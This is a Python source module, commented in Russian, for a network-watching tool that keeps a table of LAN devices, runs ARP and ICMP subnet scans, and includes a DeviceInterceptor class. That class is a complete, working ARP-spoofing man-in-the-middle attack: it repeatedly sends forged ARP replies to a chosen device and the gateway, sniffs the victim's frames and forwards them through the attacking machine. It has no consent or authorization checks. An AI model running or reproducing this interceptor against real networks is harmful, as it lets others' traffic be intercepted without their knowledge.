"""
netwatch.devices — таблица устройств сети и перехват.

Что умеет:
  * пассивное обучение: любая ARP/IP-рамка обновляет устройство
  * ARP-скан и ICMP-скан подсети (кто сидит на wifi)
  * вендор по MAC, детект рандомизированных MAC, hostname
  * DeviceInterceptor — ARP-spoof + юзерспейс-форвардинг:
    ядро НЕ роутит (не нужен ребут/перезапись реестра на Windows),
    мы сами переписываем dst-MAC и переинжектим кадр в интерфейс
"""

from __future__ import annotations

import platform
import subprocess
import threading
import time
from dataclasses import dataclass, field
from typing import Dict, List, Optional, Set

from scapy.all import ARP, Ether, IP, conf, get_if_hwaddr, sendp

from oui import vendor_for

IS_WINDOWS = platform.system() == "Windows"
IS_LINUX = platform.system() == "Linux"


# ------------------------------------------------------------- устройство

@dataclass
class Device:
    ip: str = ""
    mac: str = ""
    vendor: str = ""
    hostname: str = ""
    kind: str = "client"           # self | gateway | client
    first_seen: float = 0.0
    last_seen: float = 0.0
    pkts_in: int = 0
    pkts_out: int = 0
    bytes_in: int = 0
    bytes_out: int = 0
    ports: Set[int] = field(default_factory=set)
    intercepted: bool = False

    @property
    def pkts(self) -> int:
        return self.pkts_in + self.pkts_out

    @property
    def bytes_total(self) -> int:
        return self.bytes_in + self.bytes_out

    def kind_ru(self) -> str:
        return {"self": "эта машина", "gateway": "шлюз (роутер)",
                "client": "клиент", "unknown": "?"}.get(self.kind, self.kind)


class DeviceTable:
    def __init__(self):
        self.d: Dict[str, Device] = {}
        self.self_ip = ""
        self.self_mac = ""
        self.gw_ip = ""
        self.gw_mac = ""
        self._lock = threading.Lock()

    # ---------------------------------------------------------- установка

    def set_self(self, ip: str, mac: str) -> None:
        self.self_ip, self.self_mac = ip, mac
        with self._lock:
            dev = self.d.setdefault(ip, Device(ip=ip))
            dev.mac = mac or dev.mac
            dev.kind = "self"
            dev.vendor = vendor_for(dev.mac) or "эта машина"

    def set_gateway(self, ip: str, mac: str = "") -> None:
        if not ip:
            return
        self.gw_ip = ip
        if mac:
            self.gw_mac = mac
        with self._lock:
            dev = self.d.setdefault(ip, Device(ip=ip))
            if mac:
                dev.mac = mac
                dev.vendor = vendor_for(mac)
            dev.kind = "gateway"
            if not dev.hostname:
                dev.hostname = "роутер/шлюз"

    # ------------------------------------------------------------- обновление

    def observe_arp(self, ip: str, mac: str, ts: Optional[float] = None) -> None:
        if not ip or not mac or mac == "00:00:00:00:00:00":
            return
        ts = ts or time.time()
        with self._lock:
            dev = self.d.setdefault(ip, Device(ip=ip, first_seen=ts))
            if dev.mac != mac:
                dev.mac = mac
                dev.vendor = vendor_for(mac)
            dev.last_seen = max(dev.last_seen, ts)
            if ip == self.self_ip:
                dev.kind = "self"
            elif ip == self.gw_ip:
                dev.kind = "gateway"
            elif dev.kind == "unknown":
                dev.kind = "client"

    def observe_record(self, rec) -> None:
        """Подсчёт трафика по устройствам из любой записи пакета."""
        ts = rec.ts
        with self._lock:
            for ip, inc, out in (
                (rec.src, False, True),
                (rec.dst, True, False),
            ):
                if not ip or ":" in ip:      # ipv6 в таблицу wifi не тащим
                    continue
                dev = self.d.setdefault(ip, Device(ip=ip, first_seen=ts))
                dev.last_seen = max(dev.last_seen, ts)
                if inc:
                    dev.pkts_in += 1
                    dev.bytes_in += rec.length
                else:
                    dev.pkts_out += 1
                    dev.bytes_out += rec.length
                if rec.dport:
                    dev.ports.add(rec.dport)
                if ip == self.self_ip:
                    dev.kind = "self"
                elif ip == self.gw_ip:
                    dev.kind = "gateway"
                elif dev.kind == "unknown":
                    dev.kind = "client"
                if not dev.mac and ip == rec.src and rec.raw is not None:
                    try:
                        from scapy.all import Ether as _E
                        if rec.raw.haslayer(_E):
                            dev.mac = rec.raw[_E].src
                            dev.vendor = vendor_for(dev.mac)
                    except Exception:
                        pass

    def set_hostname(self, ip: str, name: str) -> None:
        if not name:
            return
        with self._lock:
            dev = self.d.setdefault(ip, Device(ip=ip))
            dev.hostname = name

    # ------------------------------------------------------------- выборка

    def rows(self) -> List[Device]:
        with self._lock:
            return sorted(self.d.values(),
                          key=lambda x: ({"self": 0, "gateway": 1}.get(x.kind, 2),
                                         -x.bytes_total, x.ip))

    def get(self, ip: str) -> Optional[Device]:
        with self._lock:
            return self.d.get(ip)

    def known_ips(self) -> Set[str]:
        with self._lock:
            return set(self.d.keys())

    def clear_stats(self) -> None:
        with self._lock:
            for dev in self.d.values():
                dev.pkts_in = dev.pkts_out = 0
                dev.bytes_in = dev.bytes_out = 0
                dev.ports.clear()


# ------------------------------------------------------------- сканер

def subnet_targets(ip: str, prefix: int = 24, cap: int = 8192) -> List[str]:
    """Список адресов подсети. /16 и больше — режем по cap."""
    import ipaddress
    try:
        net = ipaddress.ip_network(f"{ip}/{prefix}", strict=False)
    except Exception:
        return []
    hosts = [str(h) for h in net.hosts()]
    if len(hosts) > cap:
        hosts = hosts[:cap]
    return hosts


class NetworkScanner:
    """Скан подсети в фоне, с прогрессом и возможностью остановки."""

    def __init__(self):
        self._stop = threading.Event()
        self._thread: Optional[threading.Thread] = None
        self.running = False

    def start(self, iface: str, targets: List[str], mode: str,
              on_progress, on_done, timeout: float = 3.0) -> bool:
        if self.running:
            return False
        self._stop.clear()
        self.running = True

        def work():
            try:
                import capture as cap
                res_arp: Dict[str, str] = {}
                done = 0
                total = len(targets)

                def prog(found, scanned):
                    nonlocal done
                    done = scanned
                    on_progress(found, scanned, total, "arp")

                if mode in ("arp", "both"):
                    res_arp = cap.arp_scan(iface, targets, timeout=timeout,
                                           progress=prog, stop=self._stop)
                alive = set(res_arp.keys())
                if mode in ("ping", "both") and not self._stop.is_set():
                    rest = [t for t in targets if t not in alive] or targets

                    def prog2(found, scanned):
                        on_progress(found, scanned, total, "icmp")

                    alive |= cap.ping_scan(iface, rest, timeout=1.0,
                                           progress=prog2, stop=self._stop)
                on_done(res_arp, sorted(alive), self._stop.is_set())
            except Exception as e:
                on_done({}, [], True, error=str(e))
            finally:
                self.running = False

        self._thread = threading.Thread(target=work, daemon=True,
                                        name="netscan")
        self._thread.start()
        return True

    def stop(self) -> None:
        self._stop.set()


# --------------------------------------------------- перехват (ARP MITM)

class DeviceInterceptor:
    """
    Перехват трафика одного устройства.

    Как работает:
      1. говорим цели, что мы — шлюз (ARP reply), шлюзу — что мы — цель
      2. кадры цели приходят к нашему MAC
      3. мы переписываем ТОЛЬКО dst-MAC (src не трогаем — коммутатор не спотыкается)
         и переинжектим кадр в интерфейс: цель <-> шлюз идут через нас
      4. на стопе шлём корректные ARP-ответы, чтобы восстановить карту
    """

    def __init__(self, iface: str, target_ip: str, target_mac: str,
                 gw_ip: str, gw_mac: str, on_stats=None):
        self.iface = iface
        self.target_ip = target_ip
        self.target_mac = target_mac
        self.gw_ip = gw_ip
        self.gw_mac = gw_mac
        self.on_stats = on_stats

        try:
            self.our_mac = get_if_hwaddr(iface)
        except Exception:
            self.our_mac = "00:00:00:00:00:00"

        self.running = False
        self.forwarded_in = 0      # цель -> шлюз
        self.forwarded_out = 0     # шлюз -> цель
        self.frames_in = 0
        self.frames_out = 0
        self._sock = None
        self._sniffer = None
        self._arp_thread: Optional[threading.Thread] = None
        self._stop = threading.Event()
        self.error = ""

    # ------------------------------------------------------------- управление

    def start(self) -> bool:
        if self.running:
            return False
        if not all([self.our_mac, self.target_mac, self.gw_mac,
                    self.target_ip, self.gw_ip]):
            self.error = "не хватает MAC/IP (цель или шлюз не разрешены)"
            return False

        # сырой L2-сокет для переинжекта (один на всё — быстро)
        # scapy 2.7: conf.L2socket, старые версии: conf.L2Socket / scapy.arch
        sock_cls = (getattr(conf, "L2socket", None)
                    or getattr(conf, "L2Socket", None))
        if sock_cls is None:
            try:
                from scapy.arch import L2Socket as sock_cls
            except Exception:
                sock_cls = None
        if sock_cls is None:
            self.error = "scapy не отдал L2-сокет"
            return False
        try:
            self._sock = sock_cls(iface=self.iface)
        except Exception as e:
            self.error = f"не открылся L2-сокет: {e}"
            return False

        self._stop.clear()
        self.running = True

        # ARP-спуф-цикл
        self._arp_thread = threading.Thread(target=self._arp_loop,
                                            daemon=True, name="arp-spoofer")
        self._arp_thread.start()

        # сниффинг целевого потока + форвардинг
        try:
            from scapy.all import AsyncSniffer
            bpf = f"ip and host {self.target_ip}"
            self._sniffer = AsyncSniffer(
                iface=self.iface, prn=self._forward, filter=bpf,
                store=False, promisc=True,
            )
            self._sniffer.start()
        except Exception as e:
            self.error = f"не стартовал снифф перехвата: {e}"
            self.stop()
            return False
        return True

    def stop(self) -> None:
        self._stop.set()
        self.running = False

        # восстановление ARP-карты — правильно и несколько раз подряд
        for _ in range(3):
            self._send_correct_arp()
            time.sleep(0.3)

        if self._sniffer is not None:
            try:
                self._sniffer.stop(join=False)
            except Exception:
                pass
            self._sniffer = None
        if self._sock is not None:
            try:
                self._sock.close()
            except Exception:
                pass
            self._sock = None
        self._arp_thread = None

    # ------------------------------------------------------------- петли

    def _send(self, pkt) -> None:
        if self._sock is None:
            return
        try:
            self._sock.send(pkt)
        except Exception:
            try:
                sendp(pkt, iface=self.iface, verbose=0)
            except Exception:
                pass

    def _arp_loop(self) -> None:
        while not self._stop.is_set():
            # цель думает, что шлюз — это мы
            self._send(Ether(dst=self.target_mac, src=self.our_mac) / ARP(
                op=2, psrc=self.gw_ip, pdst=self.target_ip,
                hwsrc=self.our_mac, hwdst=self.target_mac))
            # шлюз думает, что цель — это мы
            self._send(Ether(dst=self.gw_mac, src=self.our_mac) / ARP(
                op=2, psrc=self.target_ip, pdst=self.gw_ip,
                hwsrc=self.our_mac, hwdst=self.gw_mac))
            self._stop.wait(2.0)

    def _send_correct_arp(self) -> None:
        """Честные ARP: кто где на самом деле."""
        for _ in range(2):
            self._send(Ether(dst=self.target_mac, src=self.gw_mac) / ARP(
                op=2, psrc=self.gw_ip, pdst=self.target_ip,
                hwsrc=self.gw_mac, hwdst=self.target_mac))
            self._send(Ether(dst=self.gw_mac, src=self.target_mac) / ARP(
                op=2, psrc=self.target_ip, pdst=self.gw_ip,
                hwsrc=self.target_mac, hwdst=self.gw_mac))
            time.sleep(0.1)

    def _forward(self, pkt) -> None:
        """Юзерспейс-роутинг: правим только dst-MAC и отправляем обратно."""
        if not self.running or not pkt.haslayer(Ether) or not pkt.haslayer(IP):
            return
        eth = pkt[Ether]
        if eth.dst != self.our_mac:
            return          # не к нам — не трогаем (иначе будет петля)
        ip = pkt[IP]

        if ip.src == self.target_ip:
            # цель -> мир: отправляем шлюзу
            eth.dst = self.gw_mac
            self.forwarded_in += len(pkt)
            self.frames_in += 1
        elif ip.dst == self.target_ip:
            # мир -> цель: отправляем цели
            eth.dst = self.target_mac
            self.forwarded_out += len(pkt)
            self.frames_out += 1
        else:
            return
        self._send(pkt)
        if self.on_stats:
            try:
                self.on_stats(self)
            except Exception:
                pass

    # ------------------------------------------------------------- статус

    def status(self) -> dict:
        return {
            "running": self.running,
            "target": self.target_ip,
            "target_mac": self.target_mac,
            "gw": self.gw_ip,
            "gw_mac": self.gw_mac,
            "fwd_in": self.forwarded_in,
            "fwd_out": self.forwarded_out,
            "frames_in": self.frames_in,
            "frames_out": self.frames_out,
            "error": self.error,
        }


# --------------------------------------------------- ядерный форвардинг (linux)

def enable_kernel_forward(enable: bool = True) -> bool:
    """На Linux можно дать роутингу идти через ядро вместо юзерспейса."""
    if not IS_LINUX:
        return False
    try:
        with open("/proc/sys/net/ipv4/ip_forward", "w") as f:
            f.write("1\n" if enable else "0\n")
        return True
    except Exception:
        return False
